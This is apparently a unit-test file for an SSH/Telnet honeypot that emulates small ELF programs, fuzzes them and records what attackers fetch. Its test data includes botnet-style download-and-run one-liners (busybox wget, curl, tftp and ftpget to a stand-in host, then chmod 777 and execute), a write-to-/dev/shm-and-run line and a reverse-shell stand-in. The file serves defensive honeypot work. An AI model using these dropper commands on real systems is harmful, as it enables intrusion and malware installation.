"""Very small programs: read like the real processor would, and never started."""
import asyncio
import random
import struct
import time
import unittest

import cpu
import programs
from helper import Lab, say, sit, worked
from room22 import export, tiny, why
from room22.families import visits
from room22.node import Node


def bring(sh, raw, path='/tmp/t', mode=0o755):
    sh.layer.put(path, Node('f', raw.decode('utf-8', 'surrogateescape'), mode))
    sh.log.clear()


def typed(raw):
    """The same file, as somebody without any tool writes it: in letters."""
    return ''.join('\\x%02x' % b for b in raw)


def whole(code, wide, r):
    """A program around some instructions. Its first bytes are words, numbers and an address, for the questions to point at."""
    size = 0x200
    head = b'\x7fELF' + bytes([2 if wide else 1, 1, 1]) + bytes(9)
    if wide:
        head += struct.pack('<HHIQQQIHHHHHH', 2, 62, 1, 0x400000 + size, 64, 0, 0, 64, 56, 1, 0, 0, 0) + struct.pack('<IIQQQQQQ', 1, 7, 0, 0x400000, 0x400000, size + len(code), size + len(code) + 999, 4096)
    else:
        head += struct.pack('<HHIIIIIHHHHHH', 2, 3, 1, 0x400000 + size, 52, 0, 0, 52, 32, 1, 0, 0, 0) + struct.pack('<IIIIIIII', 1, 0, 0x400000, 0x400000, size + len(code), size + len(code) + 999, 7, 4096)
    words = r.choice([b'/etc/passwd', b'/tmp/new', b'/bin/sh', b'/proc/self/exe', b'/root', b'\2\0\0\x50\xc6\x12\0\x09', b'/dev/null', b'/tmp/t', r.randbytes(40)])
    return head.ljust(0x100, b'\0') + words.ljust(0x100, b'\0') + code


class Tiny(unittest.TestCase):
    def start(self, name, line='/tmp/t', role='gpu', **kw):
        sh = sit(role, **kw)
        bring(sh, programs.BUILT[name])
        out = say(sh, line + '; echo "[$?]"')
        return out, dict(sh.log), sh

    @unittest.skipUnless(cpu.CAN, 'needs "as" and "ld"')
    def test_like_the_real_processor(self):
        """Random sums, on this computer and in tiny.py: every register and every flag."""
        seed = random.randrange(10 ** 6)
        for wide in (True, False):
            with self.subTest(seed=seed, wide=wide):
                self.assertEqual(cpu.compare(seed, 500, wide), [])

    def test_words(self):
        for name, answer in {'hello64': 'room22-is-ok\n[0]\n', 'hello32': 'room22-is-ok\n[9]\n', 'secret64': 'the answer is 42, sir\n[13]\n', 'args64': 't[1]\n', 'fork64': 'child\nmother\n[33]\n',
                             'exec64': '0\nfrom-inside\n[4]\n', 'sleep64': 'awake\n[0]\n'}.items():
            with self.subTest(name):
                out, log, _ = self.start(name)
                self.assertEqual(out.replace('/tmp/', ''), answer)
                self.assertEqual((log['small']['end'], 'no' in log['small'], 'tool' in log), ('exit', False, False))
        out, log, _ = self.start('args64', '/tmp/t one "two words"')
        self.assertEqual(out, 'two words[3]\n')
        self.assertEqual(self.start('hello64', '/tmp/t | tr a-z A-Z; x=$(/tmp/t); echo $x')[0], 'ROOM22-IS-OK\nroom22-is-ok\n[0]\n')

    def test_crash(self):
        self.assertRegex(self.start('crash64')[0], r'^bash: line 1: +\d+ Segmentation fault      \(core dumped\) /tmp/t\n\[139\]\n$')
        self.assertEqual(self.start('crash64', tty=True)[0], 'Segmentation fault (core dumped)\n[139]\n')

    def test_calls_nobody(self):
        """It wants to fetch a file. We note the link, and it gets a made-up one."""
        out, log, sh = self.start('fetch64', 'cd /tmp; ./t')
        self.assertEqual(out, 'FIN\n[5]\n')
        self.assertEqual((log['outward']['target'], log['url']['url']), ('198.18.0.9:80', 'http://198.18.0.9/bins/test.x86'))
        self.assertIn('ELF 64-bit', say(sh, 'file /tmp/got'))
        self.assertGreater(int(say(sh, 'stat -c %s /tmp/got')), 40000)
        self.assertEqual(say(sh, 'cd /tmp; ./got; echo $?'), '0\n')
        out, log, sh = self.start('back32')                  # it would give its shell away: it only stands in "ps"
        self.assertEqual((out, log['small']['end'], log['outward']['target']), ('[0]\n', 'stays', 'a shell for 198.18.0.9:4444'))
        self.assertIn('/tmp/t', say(sh, 'ps aux'))

    def test_what_we_cannot_read(self):
        for name, end in (('loop64', 'it works for a long time'), ('strange64', 'we cannot follow it')):
            began = worked()
            out, log, sh = self.start(name)
            self.assertLess(worked() - began, 1)
            self.assertEqual((out, log['small']['code'], log['tool']['what']), ('[0]\n', end, 'bot'))
        self.assertEqual(log['gap'], {'name': 'a small program', 'what': 'program', 'how': 'instruction 0f 38'})
        sh = sit('gpu')
        bring(sh, programs.BUILT['hello64'] + bytes(tiny.MOST))
        self.assertEqual((say(sh, '/tmp/t'), [k for k, _ in sh.log]), ('', ['run', 'tool']))
        bring(sh, b'\x7fELF\1\1\1' + bytes(9) + b'\2\0\x08\0' + bytes(40))
        self.assertIn('Exec format error', say(sh, '/tmp/t'))                               # for another processor

    def test_a_loop_of_them(self):
        """Thousands of starts in one line end like every other heavy line."""
        for name in ('loop64', 'hello64', 'fork64'):
            sh, began = sit('gpu'), worked()
            bring(sh, programs.BUILT[name])
            try:
                with sh.limit():
                    say(sh, 'for a in $(seq 1 150); do for b in $(seq 1 150); do /tmp/t; done; done')
            except Exception as e:
                self.assertEqual(type(e).__name__, 'SessionOver')
            self.assertLess(worked() - began, 1.5)

    def test_broken_ones(self):
        """Thousands of damaged programs: never a mistake of ours, never a long wait."""
        r, raws, slow = random.Random(), list(programs.BUILT.values()), 0
        for n in range(600):
            raw = bytearray(r.choice(raws))
            for _ in range(r.choice([1, 2, 6, 40])):
                raw[r.randrange(4 if n % 3 else 120, len(raw))] = r.randrange(256)
            if n % 7 == 0:
                raw = raw[:r.randrange(52, len(raw))]
            sh, began = sit('gpu'), worked()
            bring(sh, bytes(raw))
            with self.subTest(raw=bytes(raw).hex()):
                try:
                    with sh.limit():
                        say(sh, '/tmp/t a b < /etc/passwd')
                except Exception as e:
                    self.assertEqual(type(e).__name__, 'SessionOver')
            slow = max(slow, worked() - began)
        self.assertLess(slow, 1)

    def test_strange_questions(self):
        """Every question to the system, with numbers that make no sense, and with addresses that do."""
        r = random.Random()
        for n in range(500):
            wide, code = n % 2 == 0, b''
            for _ in range(25):
                calls = tiny.CALLS64 if wide else tiny.CALLS32
                number = r.choice([k for k, v in calls.items() if v not in ('exit', 'pause')] + [r.randrange(500)])
                args = [r.choice([0, 1, 2, 3, 4, 16, 100, 0x400000, 0x400010, 0x400100, 0x3fffff, 1 << 31, (1 << 64) - 1, r.getrandbits(64)]) for _ in range(6)]
                if wide:
                    code += b''.join(o + v.to_bytes(8, 'little') for o, v in zip((b'\x48\xb8', b'\x48\xbf', b'\x48\xbe', b'\x48\xba', b'\x49\xba', b'\x49\xb8', b'\x49\xb9'), [number] + args)) + b'\x0f\x05'
                else:
                    code += b''.join(bytes([o]) + (v & 0xffffffff).to_bytes(4, 'little') for o, v in zip((0xb8, 0xbb, 0xb9, 0xba, 0xbe, 0xbf, 0xbd), [number] + args)) + b'\xcd\x80'
            raw = whole(code, wide, r)
            sh = sit(r.choice(['gpu', 'files', 'corp']), r.choice(['root', 'www-data']), tty=n % 5 == 0)
            bring(sh, raw)
            with self.subTest(raw=raw.hex()):
                try:
                    with sh.limit():
                        say(sh, 'cd /tmp; ./t < /etc/passwd > /tmp/out')
                except Exception as e:
                    self.assertEqual(type(e).__name__, 'SessionOver')

    def test_the_visit_that_left(self):
        """A real one: bring 512 bytes with scp, start them, remove them. Now there is an answer."""
        async def work():
            async with Lab() as lab:
                conn = await lab.login()
                raw = programs.BUILT['hello64']
                async with conn.create_process('scp -t /bin/uvmtest', encoding=None) as p:
                    p.stdin.write(b'C0755 %d uvmtest\n' % len(raw) + raw + b'\0')
                    p.stdin.write_eof()
                    self.assertEqual(await p.stdout.read(), b'\0\0\0')
                r = await conn.run('LC_ALL=C /bin/uvmtest')
                self.assertEqual((r.stdout, r.exit_status), ('room22-is-ok\n', 0))
                await conn.run('LC_ALL=C rm -f /bin/uvmtest')
                line = "printf '%s' > /dev/shm/.k; chmod 777 /dev/shm/.k; /dev/shm/.k" % typed(programs.BUILT['hello32'])      # without scp, only letters
                r = await conn.run(line)
                self.assertEqual((r.stdout, r.exit_status), ('room22-is-ok\n', 9))
                async with conn.start_sftp_client() as sftp:                             # a name and nothing else
                    async with sftp.open('/var/tmp/kit.tar.gz', 'wb'):
                        pass
                conn.close()
                await conn.wait_closed()
                await asyncio.sleep(.4)
                self.assertEqual(lab.events('bug'), [])
                self.assertEqual([e['said'] for e in lab.events('small')], ['room22-is-ok\n'] * 2)
                empty, = lab.events('empty')
                self.assertEqual((empty['path'], empty['asked'].split()[-1]), ('/var/tmp/kit.tar.gz', 'close'))
        asyncio.run(work())


class Fetch(unittest.TestCase):
    """The first real attacker on the Telnet door tried these four, one after the other."""

    def test_four_ways(self):
        sh = sit('gpu')
        for line, link, file in (
                ('/bin/busybox wget http://198.18.0.9/wget.sh -O -> wget; chmod 777 wget; ./wget', 'http://198.18.0.9/wget.sh', 'wget'),
                ('curl http://198.18.0.9/curl.sh -o -> curl; chmod 777 curl; ./curl', 'http://198.18.0.9/curl.sh', 'curl'),
                ('/bin/busybox tftp -g 198.18.0.9 -r tftp.sh -l -> tftp; chmod 777 tftp; ./tftp', 'tftp://198.18.0.9/tftp.sh', 'tftp'),
                ('/bin/busybox ftpget 198.18.0.9 ftpget ftpget.sh; chmod 777 ftpget; ./ftpget', 'ftp://198.18.0.9/ftpget.sh', 'ftpget')):
            with self.subTest(line):
                sh.log.clear()
                out = say(sh, 'cd /tmp; %s; echo "[$?]"' % line)
                self.assertTrue(out.endswith('[0]\n'), out)
                self.assertEqual([d['url'] for k, d in sh.log if k == 'url'], [link])
                self.assertEqual([k for k, d in sh.log if k in ('unknown', 'gap', 'bug')], [])
                self.assertIn('/bin/bash', say(sh, 'head -1 /tmp/' + file))

    def test_other_words(self):
        sh = sit('gpu')
        for line, link, file in (('tftp 198.18.0.9 -c get a/x86', 'tftp://198.18.0.9/a/x86', 'x86'), ('tftp -r mips -g 198.18.0.9', 'tftp://198.18.0.9/mips', 'mips'), ('tftp -gr arm 198.18.0.9 6969', 'tftp://198.18.0.9:6969/arm', 'arm'),
                                 ('ftpget -v -u anonymous -p x -P 2121 198.18.0.9 one.sh', 'ftp://198.18.0.9:2121/one.sh', 'one.sh')):
            with self.subTest(line):
                sh.log.clear()
                self.assertEqual(say(sh, 'cd /tmp; rm -f %s; %s; echo $?; test -s %s && echo there' % (file, line, file)), '0\nthere\n')
                self.assertEqual([d['url'] for k, d in sh.log if k == 'url'], [link])
        self.assertIn('tftp: timeout', say(sh, 'tftp -g -r x 127.0.0.1'))
        self.assertEqual(say(sh, 'cd /tmp; curl -s --output new http://198.18.0.9/x.sh; head -1 new; ls -- - 2>&1'), "#!/bin/bash\nls: cannot access '-': No such file or directory\n")
        self.assertIn('% Total', say(sh, 'curl http://198.18.0.9/x.sh > /tmp/new'))
        self.assertNotIn('% Total', say(sh, 'curl -s http://198.18.0.9/x.sh'))
        self.assertIn('Usage: tftp', say(sh, 'tftp 198.18.0.9'))
        self.assertIn('Usage: ftpget', say(sh, 'ftpget'))
        sh.guest.person = True                               # a person meets the company's firewall
        self.assertIn('timed out', say(sh, 'ftpget 198.18.0.9 x x'))


class Reports(unittest.TestCase):
    def judged(self, *more, close=None, person=None):
        e = [{'ev': 'knock', 'client': 'x', 'hassh': 'h'}, {'ev': 'login', 'ok': True, 'user': 'root', 'password': 'x'}, *more, {'ev': 'close', 'seconds': 9, 'commands': 1, 'tries': 1, 'why': 'done', **(close or {})}]
        e = [{'t': 1000 + i * .5 + x.pop('at', 0), 'id': 'a' * 10, 'ip': '198.18.7.9', **x} for i, x in enumerate(map(dict, e))]
        v = visits(e)[0]
        v['person'] = person
        return why.judge(v, e, why.collections.Counter([why.last_line(v)]))[:2]

    def test_why(self):
        line = {'ev': 'command', 'text': '/bin/x', 'n': 1}
        test = {'ev': 'upload', 'name': 'x', 'path': '/bin/x', 'kind': 'program', 'arch': 'x86-64', 'size': 512, 'sha256': 'x'}, line, {'ev': 'run', 'path': '/bin/x', 'kind': 'program', 'sha256': 'x'}
        small = {'ev': 'small', 'path': '/bin/x', 'end': 'exit', 'code': 0, 'steps': 9, 'said': 'ok', 'asked': []}
        self.assertEqual(self.judged(*test), ('no-answer', 'guess'))                                        # before 3.2
        self.assertEqual(self.judged(*test, small), ('finished', 'likely'))
        self.assertEqual(self.judged(*test, {**small, 'no': 'instruction 0f 38'}), ('no-answer', 'likely'))
        self.assertEqual(self.judged(line, {'ev': 'key', 'print': 'f', 'note': ''}, close={'at': 32}), ('finished', 'likely'))
        self.assertEqual(self.judged(line, close={'at': 32}), ('bot-timeout', 'guess'))
        self.assertEqual(self.judged(line, close={'busy': True}, person=True), ('left', 'likely'))

    def test_gaps(self):
        rows = why.missing([{'t': 1, 'ev': 'unknown', 'name': '/tmp/.x/run', 'ip': '198.18.7.9'}, {'t': 1, 'ev': 'unknown', 'name': 'nosuch', 'ip': '198.18.7.9'}])
        self.assertEqual([r[0] for r in rows], ['no such command', 'their own file'])

    def test_lists(self):
        one = lambda **kw: {'t': time.time(), 'id': 'a' * 10, 'ip': '198.18.7.9', **kw}
        rows = {(k, v): sure for k, v, sure, *_ in export.ioc_rows([
            one(ev='url', url='-qt /tmp/x', tool='scp'), one(ev='url', url='198.18.0.9:8080/x', tool='wget'), one(ev='outward', tool='its own program', target='198.18.0.9:4444'), one(ev='outward', tool='ssh', target='-p 22 x'),
            one(ev='clue', path='/x', chat=['0xC6120009', '198.18.0.9', 'xmr.pool.example:6666'], links=['http://([^/:]+', 'http://test.example/a'])])}
        self.assertEqual(rows, {('url', '198.18.0.9:8080/x'): 60, ('server', '198.18.0.9:4444'): 75, ('chat server', '198.18.0.9'): 60, ('chat server', 'xmr.pool.example:6666'): 20, ('url', 'http://test.example/a'): 45})


if __name__ == '__main__':
    unittest.main()
